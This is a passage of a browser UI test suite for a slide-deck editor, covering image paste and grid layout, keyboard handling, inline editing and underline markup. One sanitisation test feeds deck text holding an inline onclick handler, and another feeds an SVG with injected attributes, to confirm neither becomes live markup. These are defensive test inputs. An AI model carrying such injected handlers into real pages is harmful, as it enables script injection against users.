    await _mrdInject([...body, ...c.aspects.slice(0, -1).map((a, k) => ({ type: "image", src: _tlCanvas(a, k).toDataURL("image/png") }))], base, (vp) => _tlLoaded(vp) >= n - 1 && vp.querySelectorAll("img").length === n - 1 ? vp : null);
    await _tlPasteCanvas(_tlCanvas(c.aspects[n - 1], n - 1));
    await _waitFor(() => _tlLoaded(_mrdViewport()) >= n, 4000);
    await _wait(150); await settle();
    const chosen = _tlStressMeasure();
    if (chosen.off.length) throw new Error(`${label}: off the slide: ${chosen.off.join(",")}`);
    const big = chosen.imgs.find((i) => i.scale > 2.02);
    if (big) throw new Error(`${label}: image shown at ${big.scale.toFixed(2)}x natural size`);
    const blocks = [...body, ...chosen.imgs.map((i) => ({ type: "image", src: i.src }))];
    const [cf, imf] = pasteSplitFlex(n, c.aspects[n - 1]);
    const splitProps = { layout: "image-right", contentFlex: cf, imageFlex: imf, imageCols: undefined };
    const render = async (props, ready) => { await _mrdInject(blocks, props, (vp) => _tlLoaded(vp) === n && ready(vp) ? vp : null); await settle(); return _tlStressMeasure(); };
    const alts = [];
    if (body.length) {
      const other = await render(chosen.split ? base : splitProps, (vp) => !!vp.querySelector("[data-split-image]") !== chosen.split);
      alts.push([chosen.split ? "stack" : "split", other.area]);
    }
    if (n >= 2) {
      const cols = gridColsFor(n, chosen.split ? "half" : "full");
      const eq = await render({ ...(chosen.split ? splitProps : base), imageCols: cols }, (vp) => vp.querySelector("[data-testid='image-grid']")?.getAttribute("data-image-cols") === String(cols) && !!vp.querySelector("[data-split-image]") === chosen.split);
      alts.push([`uniform ${cols}-col grid`, eq.area]);
    }
    const best = alts.reduce((b, a) => (a[1] > b[1] ? a : b), ["chosen", chosen.area]);
    return { label, ratio: chosen.area / best[1], detail: `${chosen.split ? "split" : "stack"} ${Math.round(chosen.area)} px2 vs ${best[0]} ${Math.round(best[1])} px2` };
  } finally { await _mrdUndoTo(past); }
};

uiSuite("review-fix-shortcuts", [
  { name: "Ctrl+E inside a text input does not toggle the TOC", fn: async () => {
    const tocShown = () => _$$(".concept-row").length > 0;
    if (!tocShown()) throw new Error("TOC not shown at start");
    const inp = document.createElement("input");
    document.body.appendChild(inp);
    try {
      inp.focus();
      _key("e", { ctrlKey: true });
      await new Promise((r) => setTimeout(r, 150));
      if (!tocShown()) throw new Error("Ctrl+E in an input toggled the TOC");
    } finally { if (inp.parentNode) inp.parentNode.removeChild(inp); }
  }},
], { setup: _selectFirstModule });

// ── Review fixes: image grid and image paste ────────────────────────────
const _rfiCanvas = (w, h, k) => { const cv = document.createElement("canvas"); cv.width = w; cv.height = h; const g = cv.getContext("2d"); g.fillStyle = _tlColors[k % 5]; g.fillRect(0, 0, w, h); return cv; };
const _rfiSrc = (w, h, k) => _rfiCanvas(w, h, k).toDataURL("image/png");
const _rfiPasteFile = (file) => {
  const dt = new DataTransfer(); dt.items.add(file);
  _mrdViewport().dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
};
const _rfiPng = async (w, h, k) => { const blob = await new Promise((r) => _rfiCanvas(w, h, k).toBlob(r, "image/png")); return new File([blob], `r${k}.png`, { type: "image/png" }); };
uiSuite("review-fix-image", [
  { name: "E2: a solo full-bleed image is not click-to-zoom", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const vp = await _mrdInject([{ type: "image", src: _rfiSrc(400, 300, 0) }], { imageCols: undefined }, (v) => _tlLoaded(v) === 1 ? v : null);
      if (!vp.querySelector("[data-testid='image-grid']")) throw new Error("the solo image left the grid path");
      if (vp.querySelector("[data-vela-zoomable]")) throw new Error("the solo image has a zoom wrapper");
      _click(vp.querySelector("img"));
      await _wait(200);
      const zoom = document.querySelector("[data-vela-zoom]");
      if (zoom) { zoom.click(); throw new Error("a click on the solo image opened the zoom overlay"); }
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "E3: a short last grid row is centered exactly (auto and pinned imageCols)", fn: async () => {
    const cases = [[5, undefined], [7, undefined], [2, 6], [3, 2], [5, 4]];
    for (const [n, cols] of cases) {
      const past = _hooks().getHistoryCounts().past;
      try {
        const blocks = Array.from({ length: n }, (_, k) => ({ type: "image", src: _rfiSrc(300, 300, k) }));
        const vp = await _mrdInject(blocks, { imageCols: cols }, (v) => _tlLoaded(v) === n ? v : null);
        await _wait(300); await _mrdFrame();
        const grid = vp.querySelector("[data-testid='image-grid']"), g = grid.getBoundingClientRect(), s = vp.getBoundingClientRect().width / 960;
        const rows = new Map();
        grid.querySelectorAll("[data-testid='image-grid-cell']").forEach((c) => { const r = c.getBoundingClientRect(), key = Math.round(r.top); rows.set(key, [...(rows.get(key) || []), r]); });
        if (rows.size < 2 && !(cols > n)) throw new Error(`${n} images, imageCols ${cols}: expected a short row, got ${rows.size} row(s)`);
        for (const rs of rows.values()) {
          const L = (Math.min(...rs.map((r) => r.left)) - g.left) / s, R = (g.right - Math.max(...rs.map((r) => r.right))) / s;
          if (Math.abs(L - R) > 1) throw new Error(`${n} images, imageCols ${cols}: row of ${rs.length} has margins ${L.toFixed(1)} / ${R.toFixed(1)} px`);
        }
      } finally { await _mrdUndoTo(past); }
    }
  }},
  { name: "E4: an undecodable image in a paste burst adds no block, shows a notice and keeps the rest", fn: async () => {
    const past = _hooks().getHistoryCounts().past, mark = "RFI-E4";
    try {
      await _mrdInject([{ type: "heading", text: mark }], { imageCols: undefined }, (vp) => vp?.textContent.includes(mark) && !vp.querySelector("img") ? vp : null);
      const good = [await _rfiPng(140, 90, 0), await _rfiPng(220, 90, 1)];
      const bad = new File([new Uint8Array([73, 73, 42, 0, 1, 2, 3, 4, 5, 6, 7, 8])], "bad.tif", { type: "image/tiff" });
      _rfiPasteFile(good[0]); _rfiPasteFile(bad); _rfiPasteFile(good[1]);
      const notice = await _waitFor(() => document.querySelector("[data-testid='paste-notice']"), 4000).catch(() => null);
      let got = [];
      await _waitFor(() => { got = Array.from(_mrdViewport().querySelectorAll("img")).filter((im) => im.complete && im.naturalWidth > 0).map((im) => im.naturalWidth); return got.length >= 2; }, 6000).catch(() => {});
      await _waitReal(400);
      const imageBlocks = _mrdViewport().querySelectorAll("[data-block-type='image']").length;
      if (imageBlocks !== 2) throw new Error(`${imageBlocks} image block(s) on the slide (expected 2)`);
      if (got.join(",") !== "140,220") throw new Error(`images on the slide: ${got.join(",") || "none"} (expected 140,220 in paste order)`);
      if (!notice) throw new Error("no notice for the image that could not be pasted");
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "E8: a fault in one paste is logged and the paste queue stays alive", fn: async () => {
    const past = _hooks().getHistoryCounts().past, mark = "RFI-E8";
    const warn = console.warn, warned = [], layoutFn = pasteImageLayout;
    try {
      await _mrdInject([{ type: "heading", text: mark }], { imageCols: undefined }, (vp) => vp?.textContent.includes(mark) && !vp.querySelector("img") ? vp : null);
      console.warn = (...a) => { warned.push(a); };
      pasteImageLayout = () => { throw new Error("rfi-e8-fault"); };
      _rfiPasteFile(await _rfiPng(100, 80, 2));
      await _waitFor(() => warned.length > 0, 3000).catch(() => {});
      pasteImageLayout = layoutFn;
      console.warn = warn;
      _rfiPasteFile(await _rfiPng(160, 80, 3));
      const ok = await _waitFor(() => _tlLoaded(_mrdViewport()) === 1, 4000).catch(() => null);
      if (!warned.some((a) => a.some((x) => x && x.message === "rfi-e8-fault"))) throw new Error("the paste fault was not logged");
      if (!ok) throw new Error("the paste after the fault did not land");
    } finally { pasteImageLayout = layoutFn; console.warn = warn; await _mrdUndoTo(past); }
  }},
  { name: "E7: a grid image whose natural-size cache entry was evicted stays visible", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const blocks = [{ type: "image", src: _rfiSrc(320, 200, 0) }, { type: "image", src: _rfiSrc(200, 320, 1) }];
      await _mrdInject(blocks, { imageCols: undefined }, (v) => _tlLoaded(v) === 2 ? v : null);
      await _mrdFrame();
      blocks.forEach((b) => IMAGE_NATURAL_SIZE.delete(b.src));
      const vp = await _mrdInject(blocks, { imageCols: undefined, gap: 14 }, (v) => v);
      await _wait(150); await _mrdFrame();
      const hidden = Array.from(vp.querySelectorAll("img")).filter((im) => getComputedStyle(im).visibility === "hidden").length;
      if (hidden) throw new Error(`${hidden} on-screen image(s) hidden after a cache eviction`);
      if (!blocks.every((b) => IMAGE_NATURAL_SIZE.has(b.src))) throw new Error("the evicted natural sizes were not measured again");
    } finally { await _mrdUndoTo(past); }
  }},
], { setup: _selectFirstModule });

uiSuite("hunt1-fix-sanitize", [
  { name: "HE4: the link box saves no link for free text, no-dot hosts, userinfo and other schemes", fn: async () => {
    // Runs in the real browser URL parser (Chromium percent-encodes a space in a
    // host where Node throws, so "garbage text" is only provable here).
    const cases = [
      ["garbage text", undefined], ["example", undefined], ["a@b", undefined], ["x@y.z/path", undefined],
      ["sms:123", undefined], ["tel:5551234", undefined], ["..", undefined], ["user:pw@example.com", undefined],
      ["example.com", "https://example.com/"], ["example.com:8080/x", "https://example.com:8080/x"],
      ["me@example.com", "mailto:me@example.com"], ["https://example.org/p", "https://example.org/p"],
    ];
    for (const [input, want] of cases) {
      const got = linkFromInput(input);
      if (got !== want) throw new Error(`linkFromInput(${JSON.stringify(input)}) = ${JSON.stringify(got)}, want ${JSON.stringify(want)}`);
    }
  }},
  { name: "HS3: a rendered deck SVG carries no class/role/aria-*/tabindex/autofocus; id refs stay", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const markup = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" class="status-btn" role="tree" tabindex="0" autofocus="" aria-modal="true">'
        + '<defs><linearGradient id="h1g"><stop offset="0" stop-color="#f00"/></linearGradient></defs>'
        + '<rect class="slide-nav-btn" role="button" aria-label="x" tabindex="-1" fill="url(#h1g)" width="5" height="5"/></svg>';
      const vp = await _mrdInject([{ type: "svg", markup }], null, (v) => (v && v.querySelector("linearGradient#h1g")) ? v : null);
      // The deck's own <svg> (app chrome such as lucide icons carries its own class).
      const root = vp.querySelector("linearGradient#h1g").closest("svg");
      const els = [root, ...root.querySelectorAll("*")];
      const leaked = [];
      for (const el of els) {
        for (const a of el.attributes) if (/^(class|role|tabindex|autofocus|aria-.*)$/i.test(a.name)) leaked.push(`${el.localName}@${a.name}=${a.value}`);
      }
      if (!els.some((el) => el.localName === "rect")) throw new Error("the deck SVG did not render in an svg block");
      if (leaked.length) throw new Error("attributes kept on deck SVG: " + leaked.join(", "));
      const rect = vp.querySelector("rect[fill='url(#h1g)']");
      if (!rect) throw new Error("the url(#id) gradient ref was lost");
    } finally { await _mrdUndoTo(past); }
  }},
], { setup: _selectFirstModule });

// hunt1-fix-editor: Esc/arrow order with an open zoom or Present TOC, hover
// cluster that covers no item text, IME Enter in the inline editors.
const _hfeZoomed = () => !!document.querySelector("[data-vela-zoom]");
const _hfeZoomables = () => Array.from(document.querySelectorAll("[data-vela-zoomable]")).filter((z) => z.getBoundingClientRect().width > 0 && !z.closest("[data-vela-zoom]"));
const _hfeTocPanel = () => { let p = _$("input[placeholder^='Search slides']"); while (p && !(p.style && /^translateX/.test(p.style.transform || ""))) p = p.parentElement; return p; };
const _hfeTocOpen = () => /^translateX\(0(px)?\)$/.test(_hfeTocPanel()?.style.transform || "");
const _hfeHits = (a, b) => a.left < b.right - 0.5 && a.right > b.left + 0.5 && a.top < b.bottom - 0.5 && a.bottom > b.top + 0.5;
const _hfeTextNode = (root, t) => { const w = document.createTreeWalker(root, NodeFilter.SHOW_TEXT); for (let n = w.nextNode(); n; n = w.nextNode()) if (n.nodeValue.trim() === t) return n; return null; };
uiSuite("hunt1-fix-editor", [
  { name: "HE1: with focus off the zoom overlay, Esc closes only the zoom and arrows step the zoom, not the slide", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _mrdInject([{ type: "image", src: _rfiSrc(320, 200, 0) }, { type: "image", src: _rfiSrc(200, 320, 1) }], { imageCols: undefined }, (v) => _tlLoaded(v) === 2 ? v : null);
      await _mrdFrame();
      for (const mode of ["editor", "present"]) {
        if (mode === "present") { document.activeElement?.blur?.(); _key("f"); await _waitFor(() => !_$("header"), 2000); }
        const open = async () => { _click((await _waitFor(() => _hfeZoomables()[0], 2000)).querySelector("[data-zoom-badge]")); await _waitFor(_hfeZoomed, 2000); document.activeElement?.blur?.(); await _mrdFrame(); };
        await open();
        const pos = _slidePos();
        _key("ArrowRight"); await _wait(250);
        if (_slidePos() !== pos) throw new Error(`${mode}: ArrowRight moved the slide behind the zoom`);
        if (!_hfeZoomed()) throw new Error(`${mode}: ArrowRight did not step to the next zoomable image`);
        document.activeElement?.blur?.();
        _key("Escape");
        await _waitFor(() => !_hfeZoomed(), 1500).catch(() => { throw new Error(`${mode}: Esc did not close the zoom`); });
        await _wait(200);
        if (mode === "present" && _$("header")) throw new Error("present: Esc with a zoom open also left Present");
        if (mode === "editor" && !_$("header")) throw new Error("editor: Esc changed the view");
      }
    } finally {
      if (_hfeZoomed()) window.dispatchEvent(new Event("vela-close-zoom"));
      await _exitFullscreen();
      await _mrdUndoTo(past);
    }
  }},
  { name: "HE6: Esc with the Present TOC open closes the TOC first and keeps Present", fn: async () => {
    try {
      document.activeElement?.blur?.(); _key("f");
      await _waitFor(() => !_$("header"), 2000);
      _key("e", { ctrlKey: true });
      await _waitFor(_hfeTocOpen, 2000);
      await _wait(150);
      document.activeElement?.blur?.();
      _key("Escape");
      await _waitFor(() => !_hfeTocOpen(), 1500).catch(() => { throw new Error("Esc did not close the Present TOC"); });
      await _wait(200);
      if (_$("header")) throw new Error("Esc with the Present TOC open left Present");
      // Browser-fullscreen path: the browser eats Esc and only fires fullscreenchange.
      _key("e", { ctrlKey: true });
      await _waitFor(_hfeTocOpen, 2000);
      document.dispatchEvent(new Event("fullscreenchange"));
      await _waitFor(() => !_hfeTocOpen(), 1500).catch(() => { throw new Error("browser fullscreen exit did not close the Present TOC"); });
      await _wait(200);
      if (_$("header")) throw new Error("browser fullscreen exit with the Present TOC open left Present");
      document.activeElement?.blur?.();
      _key("Escape");
      await _waitFor(() => _$("header"), 2000).catch(() => { throw new Error("the next Esc did not leave Present"); });
    } finally { await _exitFullscreen(); }
  }},
  { name: "HE2/HE3: the item hover cluster covers no item text; a click on short text edits it", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const sets = [
        [[{ type: "tag-group", items: [{ text: "ht1" }, { text: "ht2" }, { text: "ht3" }] }, { type: "comparison", items: [{ title: "Before", items: ["ha1", "ha2"] }, { title: "After", items: ["hb1"] }] }], ["ht1", "ht2", "ht3", "ha1", "ha2", "hb1"]],
        [[{ type: "steps", items: [{ title: "hs1" }, { title: "hs2" }] }, { type: "progress", items: [{ label: "hg1", value: 5 }, { label: "hg2", value: 9 }] }], ["hs1", "hs2", "hg1", "hg2"]],
      ];
      let seen = 0;
      for (const [blocks, labels] of sets) {
        const vp = await _mrdInject(blocks, { align: "center" }, (v) => labels.every((t) => _hfeTextNode(v, t)) ? v : null);
        await _wait(400); // entrance animation
        for (const t of labels) {
          const n = _hfeTextNode(vp, t);
          const host = n.parentElement;
          await _mrdHover(host); await _mrdFrame();
          const cl = _$("[data-item-cluster]", vp);
          if (cl) {
            seen++;
            const rg = document.createRange(); rg.selectNodeContents(n);
            const tr = rg.getBoundingClientRect();
            const over = Array.from(cl.querySelectorAll("button")).find((b) => _hfeHits(b.getBoundingClientRect(), tr));
            if (over) throw new Error(`"${over.title}" covers the text "${t}"`);
            const hit = document.elementFromPoint(tr.left + tr.width / 2, tr.top + tr.height / 2);
            if (hit?.closest("button")) throw new Error(`a click on "${t}" lands on "${hit.closest("button").title}"`);
          }
          await _mrdUnhover(host);
        }
      }
      if (seen < 8) throw new Error(`only ${seen} item hover clusters were shown`);
      // Click the middle tag: it edits, it is not deleted.
      const vp = await _mrdInject(sets[0][0], { align: "center" }, (v) => _hfeTextNode(v, "ht2") ? v : null);
      await _wait(400);
      const host = _hfeTextNode(vp, "ht2").parentElement;
      await _mrdHover(host); await _mrdFrame();
      const rg = document.createRange(); rg.selectNodeContents(_hfeTextNode(vp, "ht2"));
      const tr = rg.getBoundingClientRect();
      _click(document.elementFromPoint(tr.left + tr.width / 2, tr.top + tr.height / 2));
      await _waitFor(() => _$("[contenteditable='true']", _mrdViewport()), 1500).catch(() => { throw new Error("a click on a short tag did not start the inline edit"); });
      _key("Escape"); await _mrdFrame();
      const tags = (_hooks().getCurrentSlideForTest()?.blocks?.[0]?.items || []).map((i) => i.text).join();
      if (tags !== "ht1,ht2,ht3") throw new Error(`the click changed the tags: ${tags}`);
    } finally {
      document.activeElement?.blur?.();
      await _mrdUndoTo(past);
    }
  }},
  { name: "HE5: Enter during IME composition does not commit the inline text or SVG label editor", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    const ime = (el) => el.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", keyCode: 229, isComposing: true, bubbles: true, cancelable: true }));
    const enter = (el) => el.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", keyCode: 13, bubbles: true, cancelable: true }));
    try {
      await _mrdInject([{ type: "heading", text: "HFE ime" }, { type: "cycle", items: [{ label: "HFEa" }, { label: "HFEb" }, { label: "HFEc" }] }], null, (vp) => vp?.textContent.includes("HFEc") ? vp : null);
      await _wait(400);
      _click(await _waitFor(() => _tlEditNode("HFE ime"), 2000));
      const ed = await _waitFor(() => _$("[contenteditable='true']", _mrdViewport()), 1500);
      ime(ed); await _mrdFrame();
      if (!ed.isConnected || !ed.isContentEditable) throw new Error("a composing Enter closed the inline text editor");
      enter(ed);
      await _waitFor(() => !_$("[contenteditable='true']", _mrdViewport()), 1500).catch(() => { throw new Error("a plain Enter did not commit the inline text editor"); });
      const lbl = await _waitFor(() => Array.from(_mrdViewport().querySelectorAll("text[data-svg-edit]")).find((t) => t.textContent.trim() === "HFEa"), 2000);
      lbl.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
      const inp = await _waitFor(() => _$("[data-testid='svg-text-edit']", _mrdViewport()), 1500);
      ime(inp); await _mrdFrame();
      if (!_$("[data-testid='svg-text-edit']", _mrdViewport())) throw new Error("a composing Enter closed the SVG label editor");
      enter(_$("[data-testid='svg-text-edit']", _mrdViewport()));
      await _waitFor(() => !_$("[data-testid='svg-text-edit']", _mrdViewport()), 1500).catch(() => { throw new Error("a plain Enter did not commit the SVG label editor"); });
    } finally {
      document.activeElement?.blur?.();
      await _mrdUndoTo(past);
    }
  }},
], { setup: _selectFirstModule });

// ── Bug-hunt round 1 fixes: image paste and placement ───────────────────
const _h1Heavy = [{ type: "heading", text: "H1 heavy" }, { type: "bullets", items: ["one long bullet point with lots of words in it to wrap", "two long bullet point with lots of words in it to wrap", "three long bullet point with lots of words in it", "four long bullet point with lots of words in it", "five long bullet point with lots of words", "six long bullet point with lots of words", "seven long bullet point"] }, { type: "text", text: "Footer text that must stay on the slide." }];
const _h1CellWidths = (vp) => Array.from(vp.querySelectorAll("[data-testid='image-grid-cell']")).map((c) => c.getBoundingClientRect().width);
const _h1Imgs = (vp) => Array.from(vp.querySelectorAll("img")).filter((im) => im.complete && im.naturalWidth > 0);
const _h1Paste = (files) => {
  const dt = new DataTransfer(); files.forEach((f) => dt.items.add(f));
  _mrdViewport().dispatchEvent(new ClipboardEvent("paste", { clipboardData: dt, bubbles: true, cancelable: true }));
};
const _h1Heading = async (mark) => _mrdInject([{ type: "heading", text: mark }], { imageCols: undefined }, (vp) => vp?.textContent.includes(mark) && !vp.querySelector("img") ? vp : null);
uiSuite("hunt1-fix-image", [
  { name: "HI1: same-aspect photos next to a wide banner are drawn at the same size", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const blocks = [{ type: "image", src: _rfiSrc(1200, 200, 0) }, ...[1, 2, 3, 4].map((k) => ({ type: "image", src: _rfiSrc(400, 300, k) }))];
      await _mrdInject(blocks, { imageCols: undefined }, (v) => _tlLoaded(v) === 5 ? v : null);
      await _wait(500); await _mrdFrame();
      const photos = _tlMeasure().imgs.slice(1).map((i) => i.w);
      if (photos.length !== 4) throw new Error(`${photos.length} photos rendered`);
      if (Math.min(...photos) < 0.98 * Math.max(...photos)) throw new Error(`photo widths differ: ${photos.map((w) => w.toFixed(0)).join(", ")}`);
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "HI2: wide banners under heavy text shrink; the text keeps its size", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      let vp = await _mrdInject(_h1Heavy, { imageCols: undefined }, (v) => v?.textContent.includes("H1 heavy") && !v.querySelector("img") ? v : null);
      await _wait(300); await _mrdFrame();
      const h0 = vp.querySelector("[data-block-type='heading']").getBoundingClientRect().height;
      const banners = [0, 1, 2, 3].map((k) => ({ type: "image", src: _rfiSrc(2000, 100, k) }));
      vp = await _mrdInject([..._h1Heavy, ...banners], { imageCols: undefined }, (v) => _tlLoaded(v) === 4 ? v : null);
      await _wait(600); await _mrdFrame();
      const h1 = vp.querySelector("[data-block-type='heading']").getBoundingClientRect().height, m = _tlMeasure();
      if (m.outside) throw new Error(`${m.outside} text block(s) off the slide`);
      if (h1 < 0.97 * h0) throw new Error(`the text was scaled down: heading ${h0.toFixed(1)} -> ${h1.toFixed(1)} px`);
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "HI3: an evicted image aspect is measured again; the on-screen grid does not change", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const blocks = [{ type: "image", src: _rfiSrc(150, 450, 0) }, { type: "image", src: _rfiSrc(640, 360, 1) }];
      let vp = await _mrdInject(blocks, { imageCols: undefined }, (v) => _tlLoaded(v) === 2 ? v : null);
      await _wait(500); await _mrdFrame();
      const before = _h1CellWidths(vp);
      if (!(before.length === 2 && before[1] > 2 * before[0])) throw new Error(`precondition: expected aspect-sized cells, got ${before.map((w) => w.toFixed(0)).join(", ")}`);
      blocks.forEach((b) => IMAGE_ASPECT_CACHE.delete(b.src));
      // Re-render without a layout change (speakerNotes is not a layout input).
      vp = await _mrdInject(blocks, { imageCols: undefined, speakerNotes: "h1-hi3" }, (v) => v);
      await _wait(500); await _mrdFrame();
      const after = _h1CellWidths(vp);
      if (!blocks.every((b) => IMAGE_ASPECT_CACHE.has(b.src))) throw new Error("the evicted aspects were not measured again");
      if (after.some((w, k) => Math.abs(w - before[k]) > 1)) throw new Error(`grid changed after eviction: ${before.map((w) => w.toFixed(0))} -> ${after.map((w) => w.toFixed(0))}`);
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "HI4: a corrupt image with an allowed type shows a notice and adds no block", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _h1Heading("H1-HI4");
      _h1Paste([new File(["this is not a png at all, garbage bytes"], "bad.png", { type: "image/png" })]);
      _h1Paste([await _rfiPng(140, 90, 1)]);
      const notice = await _waitFor(() => document.querySelector("[data-testid='paste-notice']"), 4000).catch(() => null);
      await _waitFor(() => _h1Imgs(_mrdViewport()).length >= 1, 5000).catch(() => {});
      await _waitReal(400);
      const n = _mrdViewport().querySelectorAll("[data-block-type='image']").length;
      if (n !== 1) throw new Error(`${n} image block(s) on the slide (expected 1)`);
      if (!notice) throw new Error("no notice for the image that could not be pasted");
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "HI6: one paste event with two images pastes both, in order", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _h1Heading("H1-HI6");
      _h1Paste([await _rfiPng(140, 90, 0), await _rfiPng(220, 90, 1)]);
      let got = [];
      await _waitFor(() => { got = _h1Imgs(_mrdViewport()).map((im) => im.naturalWidth); return got.length >= 2; }, 5000).catch(() => {});
      if (got.join(",") !== "140,220") throw new Error(`images on the slide: ${got.join(",") || "none"} (expected 140,220)`);
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "HI7: a transparent PNG keeps its transparency", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _h1Heading("H1-HI7");
      const cv = document.createElement("canvas"); cv.width = 200; cv.height = 100;
      const g = cv.getContext("2d"); g.fillStyle = "#3b82f6"; g.fillRect(40, 20, 120, 60);
      const blob = await new Promise((r) => cv.toBlob(r, "image/png"));
      _h1Paste([new File([blob], "alpha.png", { type: "image/png" })]);
      const img = await _waitFor(() => _h1Imgs(_mrdViewport())[0], 5000);
      if (!/^data:image\/png;base64,/.test(img.getAttribute("src"))) throw new Error(`stored as ${img.getAttribute("src").slice(0, 22)}`);
      const t = document.createElement("canvas"); t.width = img.naturalWidth; t.height = img.naturalHeight;
      const tg = t.getContext("2d"); tg.drawImage(img, 0, 0);
      const corner = tg.getImageData(0, 0, 1, 1).data[3], mid = tg.getImageData(100, 50, 1, 1).data[3];
      if (corner !== 0 || mid !== 255) throw new Error(`alpha corner ${corner} / center ${mid} (expected 0 / 255)`);
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "HI8: pastes queued before a module switch land on their original slide, in order", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _h1Heading("H1-HI8");
      const rows = _$$(".concept-row");
      if (rows.length < 2) throw new Error("the test deck needs two modules");
      const from = _hooks().getSelection();
      const files = [await _rfiPng(120, 90, 0), await _rfiPng(160, 90, 1), await _rfiPng(200, 90, 2)];
      files.forEach((f) => _h1Paste([f]));
      _click(rows[1]);
      await _waitFor(() => { const s = _hooks().getSelection(); return s && s.itemId !== from.itemId; }, 2000);
      await _waitReal(2500);
      _click(rows[0]);
      await _waitFor(() => { const s = _hooks().getSelection(); return s && s.itemId === from.itemId; }, 2000);
      const vp = await _waitFor(() => { const v = _mrdViewport(); return v?.textContent.includes("H1-HI8") && _h1Imgs(v).length >= 3 ? v : null; }, 4000).catch(() => null);
      const got = vp ? _h1Imgs(vp).map((im) => im.naturalWidth).join(",") : "none";
      if (got !== "120,160,200") throw new Error(`images on the original slide: ${got} (expected 120,160,200)`);
    } finally { await _mrdUndoTo(past); }
  }},
], { setup: _selectFirstModule });

// ── WP7: Ctrl+U underline is saved as ++text++ and shows underlined ──
// (This whole part is release-excluded by concat.py --release.)
const _ulSaved = (marker) => {
  const snap = _hooks().capturePostDemoFlushForTest?.();
  let hit = null;
  const walk = (v) => {
    if (hit) return;
    if (typeof v === "string") { if (v.includes(marker)) hit = v; }
    else if (v && typeof v === "object") for (const k of Object.keys(v)) walk(v[k]);
  };
  walk(snap && snap.state);
  return hit;
};
const _ulOpenEditor = async (vp, shown, partial) => {
  const disp = Array.from(vp.querySelectorAll("[data-block-type='text'] div")).find((d) => (partial ? d.textContent.includes(shown) : d.textContent === shown) && d.style.cursor === "pointer");
  if (!disp) throw new Error("text block is not editable");
  _click(disp);
  const ed = await _waitFor(() => vp.querySelector("[data-block-type='text'] [contenteditable]"), 1500);
  ed.focus();
  return ed;
};
uiSuite("wp7-underline", [
  { name: "Ctrl+U saves ++text++, renders an underlined span, undo restores", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const vp = await _mrdInject([{ type: "text", text: "WP7U base" }], { layout: undefined }, (v) => v?.textContent.includes("WP7U base") ? v : null);
      const afterInject = _hooks().getHistoryCounts().past;
      const ed = await _ulOpenEditor(vp, "WP7U base");
      const sel = window.getSelection(); sel.selectAllChildren(ed); sel.collapseToEnd();
      document.execCommand("insertText", false, " under");
      const tw = document.createTreeWalker(ed, NodeFilter.SHOW_TEXT);
      let tn = null;
      while (tw.nextNode()) if (tw.currentNode.textContent.includes("under")) tn = tw.currentNode;
      if (!tn) throw new Error("typed text not found");
      const at = tn.textContent.lastIndexOf("under");
      const r = document.createRange(); r.setStart(tn, at); r.setEnd(tn, at + 5);
      sel.removeAllRanges(); sel.addRange(r);
      const ev = new KeyboardEvent("keydown", { key: "u", ctrlKey: true, bubbles: true, cancelable: true });
      ed.dispatchEvent(ev);
      if (!ev.defaultPrevented) throw new Error("Ctrl+U was not handled by the editor");
      if (!ed.querySelector("u")) throw new Error("Ctrl+U did not underline the selection");
      ed.blur();
      const saved = await _waitFor(() => _ulSaved("WP7U base") === "WP7U base ++under++" ? true : null, 2000)
        .catch(() => { throw new Error(`saved text is ${JSON.stringify(_ulSaved("WP7U base"))}`); });
      if (!saved) throw new Error("not saved");
      const span = await _waitFor(() => _mrdViewport().querySelector("[data-block-type='text'] span[data-vela-u]"), 1500);
      if (span.textContent !== "under" || !getComputedStyle(span).textDecorationLine.includes("underline"))
        throw new Error("rendered text has no underlined span");
      if (_mrdViewport().textContent.includes("++")) throw new Error("the ++ markers are visible");
      if (_hooks().getHistoryCounts().past !== afterInject + 1) throw new Error("the edit did not make one undo step");
      _key("z", { ctrlKey: true });
      await _waitFor(() => !_mrdViewport().querySelector("span[data-vela-u]") && _ulSaved("WP7U base") === "WP7U base", 2000)
        .catch(() => { throw new Error("undo did not restore the text without underline"); });
    } finally { await _mrdUndoTo(past); }
  }},
  { name: "literal C++ / i++ stay text; deck markup stays literal in the editor", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      const txt = 'C++ and i++ <u onclick="window.__wp7ul=1">z</u> ++y++';
      const vp = await _mrdInject([{ type: "text", text: txt }], { layout: undefined }, (v) => v?.textContent.includes("C++ and i++") ? v : null);
      const spans = vp.querySelectorAll("[data-block-type='text'] span[data-vela-u]");
      if (spans.length !== 1 || spans[0].textContent !== "y") throw new Error(`expected one underline span "y", got ${spans.length}`);
      if (vp.querySelector("[data-block-type='text'] u")) throw new Error("deck <u> became markup");
      // Ingress sanitizing may strip the tag text; either way it must never be markup.
      const ed = await _ulOpenEditor(vp, "C++ and i++", true);
      const us = ed.querySelectorAll("u");
      if (us.length !== 1 || us[0].textContent !== "y" || us[0].attributes.length) throw new Error("editor HTML has deck markup");
      if (ed.querySelector("[onclick]")) throw new Error("deck markup became live in the editor");
